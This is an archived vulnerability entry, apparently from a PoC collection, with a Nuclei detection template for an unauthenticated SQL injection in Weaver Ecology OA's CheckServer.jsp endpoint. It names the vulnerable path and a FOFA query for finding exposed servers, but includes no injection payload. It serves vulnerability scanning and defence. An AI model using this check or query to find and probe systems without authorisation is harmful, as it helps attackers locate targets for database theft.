---
title: 'weaver-checkserver-sqli: Ecology OA CheckServer - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver CheckServer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-checkserver-sqli.yaml
biupoc_url: https://poc.biu.life/ti/S7kYxNa9AttYDqpMCbETaC7nTaN6TSEwm8PeC27Pc5o647aioGEuJPdTQaenxIXXPRNY9VgEZyLrSW69uCviWCJ0P2joZ4kGQkUPQrYB5w
references:
- https://s4e.io/tools/ecology-oa-sql-injection
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/weaver-ecology-workflowservicexml-sqli.yaml
- https://stack.chaitin.com/vuldb/detail/45c33cdd-ced0-44b5-b067-1ae9e8dcee0f
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://www.tenable.com/cve/CVE-2025-34038
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://vuldb.com/vuln/285230
- https://medium.com/@ekmgoorloutz26085/critical-sql-injection-vulnerability-in-weaver-e-cology-oa-what-you-need-to-know-8a48e1dfea4e
- https://dev.to/sharon_42e16b8da44dabde6d/unauthenticated-sql-injection-found-in-weaver-e-cology-platform-jng
- https://github.com/fliggyaa/fscanpoc
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://app.opencve.io/cve/?vendor=weaver
---

# weaver-checkserver-sqli: Ecology OA CheckServer - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S7kYxNa9AttYDqpMCbETaC7nTaN6TSEwm8PeC27Pc5o647aioGEuJPdTQaenxIXXPRNY9VgEZyLrSW69uCviWCJ0P2joZ4kGQkUPQrYB5w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver CheckServer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology OA system improperly filters incoming data from users, resulting in a SQL injection vulnerability. Remote and unauthenticated attackers can use this vulnerability to conduct SQL injection attacks and steal sensitive database information.

## PoC

```yaml
id: weaver-checkserver-sqli

info:
  name: Ecology OA CheckServer - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    Ecology OA system improperly filters incoming data from users, resulting in a SQL injection vulnerability. Remote and unauthenticated attackers can use this vulnerability to conduct SQL injection attacks and steal sensitive database information.
  reference:
    - https://stack.chaitin.com/techblog/detail?id=81
    - https://github.com/lal0ne/vulnerability/blob/main/%E6%B3%9B%E5%BE%AE/E-Cology/CheckServer/README.md
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/weaver-ecology-oa-plugin-checkserver-setting-sqli.yaml
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-cology
    fofa-query: app="泛微-协同办公OA"
  tags: weaver,ecology,sqli,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/mobile/plugin/CheckServer.jsp?type=mobileSetting"

    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains_all(header, 'application/json','ecology_')"
          - contains(body, 'error\":\"system error') && !contains(body, 'securityIntercept')
        condition: and
# digest: 4b0a004830460221009deea447d2c06607ea87780c8c410330580e2693548570d24c7c17458984af49022100c9c687ebe04e7b35924dc4c60af36115de953defaf78b5d535fd665124f73d39:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-checkserver-sqli-ecology-oa-checkserver-sql-injection.yaml`](../../pocs/2025/2025_weaver-checkserver-sqli-ecology-oa-checkserver-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-checkserver-sqli.yaml
- https://s4e.io/tools/ecology-oa-sql-injection
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/weaver-ecology-workflowservicexml-sqli.yaml
- https://stack.chaitin.com/vuldb/detail/45c33cdd-ced0-44b5-b067-1ae9e8dcee0f
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://www.tenable.com/cve/CVE-2025-34038
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://vuldb.com/vuln/285230
- https://medium.com/@ekmgoorloutz26085/critical-sql-injection-vulnerability-in-weaver-e-cology-oa-what-you-need-to-know-8a48e1dfea4e
- https://dev.to/sharon_42e16b8da44dabde6d/unauthenticated-sql-injection-found-in-weaver-e-cology-platform-jng
- https://github.com/fliggyaa/fscanpoc
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://app.opencve.io/cve/?vendor=weaver
